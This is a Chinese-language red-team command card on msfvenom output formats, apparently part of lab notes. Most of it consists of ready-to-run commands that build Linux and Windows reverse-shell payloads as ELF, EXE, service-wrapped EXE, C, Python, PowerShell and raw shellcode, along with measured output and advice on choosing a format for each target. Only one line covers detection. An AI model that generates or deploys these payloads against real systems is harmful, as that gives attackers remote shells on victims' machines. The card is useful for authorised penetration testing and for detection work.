# msfvenom 输出格式（R-MSF-10）

- 适用系统与版本：Linux；实测 msfvenom（Metasploit Framework 6.5.7-dev）。
- 前提：已确定载荷路径。
- 占位符：`<LHOST>`、`<LPORT>`、`<OUTFILE>`。
- 证据状态：靶场实测（`work/redteam/lab-20261224/raw/run3.txt` 第 61–106 行）。

## 常用格式与适用场景

```bash
# elf：Linux 可执行文件；exe：Windows GUI 可执行；exe-service：Windows 服务包装
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o shell.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o shell.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe-service -o svc.exe
```

实测体积与 `file` 结果：

```text
rev.elf:     194 bytes   ELF 64-bit LSB executable, x86-64, statically linked, no section header
rev.exe:     7680 bytes  PE32+ executable for MS Windows 4.00 (GUI), x86-64, 5 sections
revsvc.exe:  5632 bytes  PE32+ executable for MS Windows 4.00 (GUI), x86-64, 6 sections
```

判读：`exe-service` 与 `exe` 差 1 个节、体积不同，区别在于服务入口导出；Windows 侧按执行方式（直接运行 vs 被服务控制管理器拉起）选。

## 文本/脚本格式

```bash
# c：float/unsigned char 数组；python：bytes 拼接；bash/powershell：脚本装载
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f c -o shell.c
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f python -o shell.py
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f powershell -o shell.ps1
```

实测输出：

```text
Payload size: 44 bytes
Final size of c file: 212 bytes
# c 文件内容：unsigned char buf[] = "\x48\xb8\x2f\x62\x69\x6e...";
# python 文件内容：buf = b""  buf += b"\x48\xb8..."
# powershell：Payload size: 509 bytes
```

判读：`-f c` 生成的是 C 数组（212 字节含声明），不是可直接运行的 ELF，需要放进加载器编译；`-f python` 同理。`bash` 格式在 Linux 载荷上会按平台自动选 `cmd` 架构（实测打印 `No arch selected, selecting arch: cmd from the payload`）。

## raw 格式

```bash
# raw：纯机器码，无容器；后续嵌入或配合编码器
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.raw
```

## 失败输出与下一分支

- 需要 Windows 可执行却用了 `-f elf` 或其反：格式与平台不匹配，按目标重新指定 `-f`。
- 文本格式无法直接执行：只是字节数组，另写加载代码；见 [Shellcode命令卡/生成与提取.md](../Shellcode命令卡/生成与提取.md)。

## 对应检测观测

- 生成产物落盘：命令行的 `msfvenom`、输出文件名与后续加载行为可在 EDR 遥测中关联。

## 来源与许可

- 实测来自 MSF 6.5.7-dev（BSD）。
